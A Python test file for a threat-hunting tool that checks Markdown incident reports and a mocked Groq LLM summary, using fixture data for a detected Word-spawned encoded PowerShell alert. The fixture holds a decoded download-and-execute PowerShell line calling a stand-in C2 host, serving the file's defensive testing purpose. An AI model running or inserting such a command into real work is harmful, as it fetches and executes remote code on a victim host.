"""Tests for Milestone 7: Markdown escalation reports and optional Groq summary."""

from __future__ import annotations

from pathlib import Path

import httpx

from hosthunt.models import Alert, Incident, ScoreReason
from hosthunt.report import generate_groq_summary, write_incident_report


def test_write_incident_markdown_report(tmp_path: Path) -> None:
    al = Alert(
        id=1,
        rule_id="hh-0002-encoded-obfuscated-powershell",
        rule_title="Encoded or Obfuscated PowerShell Execution",
        severity="high",
        technique_id="T1059.001, T1027",
        description="PowerShell encoded command",
        false_positives=["SCCM deployment scripts"],
        event_id=1,
        sysmon_event_id=1,
        timestamp="2024-05-01T10:01:00Z",
        host="WS-FIN-01",
        user="CORP\\alice",
        image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -enc SQBFAFgA",
        decoded_command="IEX (New-Object Net.WebClient).DownloadString('http://evil-c2.example.com/p.ps1')",
        process_chain=["explorer.exe", "WINWORD.EXE", "powershell.exe"],
    )
    inc = Incident(
        id=1,
        incident_key="ws-fin-01::{p-1}::1",
        title="[ESCALATE] Encoded or Obfuscated PowerShell Execution on WS-FIN-01",
        host="WS-FIN-01",
        user="CORP\\alice",
        start_time="2024-05-01T10:01:00Z",
        end_time="2024-05-01T10:01:00Z",
        score=95,
        verdict="escalate",
        score_reasons=[
            ScoreReason("base_severity", 40, "Highest alert severity is 'high'"),
            ScoreReason("malicious_ioc", 30, "Malicious domain evil-c2.example.com"),
            ScoreReason("multi_technique", 15, "2 techniques"),
            ScoreReason("office_or_browser_root", 10, "Originated from WINWORD.EXE"),
        ],
        techniques=["T1059.001", "T1027"],
        alert_ids=[1],
        process_chain=["explorer.exe", "WINWORD.EXE", "powershell.exe"],
        iocs=[
            {
                "ioc_type": "domain",
                "value": "evil-c2.example.com",
                "verdict": "malicious",
                "source": "offline_mock",
                "reason": "Sample malicious C2 domain",
            }
        ],
        decoded_commands=[al.decoded_command or ""],
        false_positive_notes=["SCCM deployment scripts"],
    )

    out_path = write_incident_report(inc, [al], tmp_path, llm_summary="AI summary text.")
    assert out_path.exists()
    text = out_path.read_text(encoding="utf-8")

    assert "[AI-Generated Summary — Groq LLM]" in text
    assert "## Executive Triage Summary" in text
    assert "### Score Breakdown" in text
    assert "## Process Tree" in text
    assert "## Alert Timeline" in text
    assert "## MITRE ATT&CK Techniques" in text
    assert "## Decoded Commands" in text
    assert "## Indicators of Compromise" in text
    assert "## Likely False-Positive Considerations" in text
    assert "## Recommended Response Actions" in text
    assert "ESCALATE" in text
    assert "explorer.exe -> WINWORD.EXE -> powershell.exe" in text
    assert "https://attack.mitre.org/techniques/T1059/001/" in text
    assert "evil-c2.example.com" in text
    assert "DownloadString" in text
    assert "Isolate host" in text


def test_groq_summary_mocked_and_safe_without_key(monkeypatch) -> None:
    inc = Incident(
        id=1,
        incident_key="k",
        title="Test",
        host="WS-01",
        user="alice",
        start_time="2024-05-01T10:00:00Z",
        end_time="2024-05-01T10:00:00Z",
        score=70,
        verdict="escalate",
        score_reasons=[],
        techniques=["T1059.001"],
        alert_ids=[1],
        process_chain=["WINWORD.EXE", "powershell.exe"],
    )
    monkeypatch.delenv("GROQ_API_KEY", raising=False)
    assert generate_groq_summary(inc, []) is None

    transport = httpx.MockTransport(
        lambda req: httpx.Response(
            200,
            json={"choices": [{"message": {"content": "Word spawned encoded PowerShell on WS-01."}}]},
        )
    )
    summary = generate_groq_summary(
        inc, [], api_key="groq-test-key", client=httpx.Client(transport=transport)
    )
    assert summary == "Word spawned encoded PowerShell on WS-01."
